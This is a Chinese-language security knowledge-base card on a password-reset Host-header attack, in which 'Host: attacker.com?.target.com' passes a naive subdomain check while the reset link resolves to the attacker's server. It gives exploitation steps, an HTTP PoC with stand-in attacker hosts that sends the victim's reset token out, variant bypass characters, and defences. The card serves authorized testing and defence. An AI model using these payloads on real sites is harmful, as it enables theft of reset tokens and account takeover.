---
id: web-generic-auth-password-reset-host-subdomain-validation-question-mark-bypass
title: '密码重置 Host 头子域校验绕过：Host: attacker.com?.target.com 让校验通过而链接域名解析到攻击者'
type: scenario
domain: web
path: web/generic/auth
technique: password-reset-host-header-subdomain-validation-question-mark-bypass
tags:
- auth
- password-reset
- host-header
- validation-bypass
- token-theft
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1000
  verified_at: '2026-11-22T00:16:06+08:00'
  notes: 已对照原文与图片核对：Mavenlink 案例邮件链接为 https://example.com?.mavenlink.com/password_reset_requests/...，服务端接受 Host 中的问号、而把域名改为非 mavenlink.com 会拒绝发信，卡片把 example.com?.mavenlink.com 泛化为 attacker.com?.target.com 的机制与 URL 解析语义描述正确。既有 host-header-validation-bypass-ambiguity 卡未覆盖问号绕过，基础 Host 投毒卡前提是无校验，均非同链。批量收件人场景已有 GitLab 数组卡覆盖，手机号 sqrt 布尔注入原文仅图片示意、无源码细节，不单独建卡合理。未复跑 PoC。
url: /docs/web/generic/auth/web-generic-auth-password-reset-host-subdomain-validation-question-mark-bypass/
draft: false
kb_aliases:
- Host 头问号绕过
- 子域校验绕过 Host
- example.com?.mavenlink.com
- 密码重置 token 劫持
- Host header validation bypass password reset
---

## 一句话结论

当密码重置链接的主机名取自请求 `Host` 头，且服务端做了"必须是 target.com 的子域"这类校验时，可用 `Host: attacker.com?.target.com` 让校验通过（字符串包含/后缀匹配 target.com），而浏览器把 `?` 当作 query 起始符、真正的连接域名是 `attacker.com`——受害者点击邮件里的 `https://attacker.com?.target.com/reset?token=...` 时，重置 token 就出现在攻击者的访问日志里，进而重置任意用户密码。

## 原理

- 重置链接拼接：`https://<host>/reset?token=...`，`<host>` 来自 `$_SERVER['HTTP_HOST']` 或框架 URL 生成器（信任 Host/X-Forwarded-Host）。
- 服务端防 Host 投毒时常做白名单校验，例如要求 `host` 以 `.target.com` 结尾/包含 `target.com`，否则拒绝发信。
- **校验与 URL 解析的差异**：`attacker.com?.target.com` 作为一个字符串仍"包含/以 target.com 结尾"，能通过朴素校验；但按 URL 语义，`?` 之后是 query，`https://attacker.com?.target.com/reset?token=x` 的主机是 `attacker.com`，后面的 `?.target.com` 属于 query 的一部分。
- 受害者点击后，请求发往攻击者服务器，路径/查询里带 token；攻击者用该 token 在真实站点重置受害者密码。
- 与直接 Host 投毒的差别：目标存在子域校验，必须利用校验逻辑与 URL 解析器的不一致（`?`、`@`、`#`、大小写/尾点等字符）绕过后才能把域名指向攻击者。

## 触发条件

- 密码重置邮件链接的主机名来自 Host/X-Forwarded-Host。
- 服务端对 Host 做了子域/包含式校验（未严格按 URL 解析后比较主机名）。
- 受害者会点击重置链接（社工/自动化），攻击者能接收外部 HTTP 请求。
- 仅用于授权测试。

## 利用步骤

1. 正常提交忘记密码，观察邮件链接使用的域名来源；测试篡改 Host 为任意域是否被拒绝（确认存在子域校验）。
2. 构造绕过：尝试 `Host: attacker.com?.target.com`（或 `#`、`@`、尾点等），观察是否仍发信、邮件中的链接形式。
3. 确认链接形如 `https://attacker.com?.target.com/...`；在攻击者服务器监听该域名并记录请求路径/query。
4. 触发受害者邮箱的重置邮件，等待点击；从访问日志提取 token。
5. 使用 token 在真实站点重置受害者密码并登录验证；测试环境可用无头浏览器模拟点击。

## PoC

```http
POST /password/reset HTTP/1.1
Host: attacker.example?.target.example
Content-Type: application/x-www-form-urlencoded

email=victim@target.example
```

生成的邮件链接（示意）：

```text
https://attacker.example?.target.example/reset?token=<victim-token>
```

浏览器实际连接 `attacker.example`，`?.target.example/reset?token=...` 进入攻击者日志。

## 变体与关联

- 基础 Host 投毒（无校验场景）：见 [[web-generic-auth-password-reset-host-header-poisoning]]。
- 同类字符差异绕过：`target.example@attacker.example`（userinfo）、`attacker.example#.target.example`（fragment）、大小写/尾点、反斜杠、`X-Forwarded-Host` 多值等，取决于校验实现与 URL 解析库。
- 若校验在白名单内枚举子域，可注册/占用目标域下可控子域（如 SaaS 子域）再投毒。

## 检测与防御

- 检测：Host/X-Forwarded-Host 中出现 `?`、`#`、`@`、非常规点号等字符；重置邮件链接域名与业务域名不一致；异常外带 token 的访问日志。
- 防御：重置链接域名使用固定配置而非请求头；必须动态生成时用严格 URL 解析得到 hostname 再与白名单精确比较，拒绝含 `?`/`#`/`@`/非法端口的 Host；反向代理层覆盖 X-Forwarded-Host；邮件链接改为站内相对跳转 + 一次性 token。
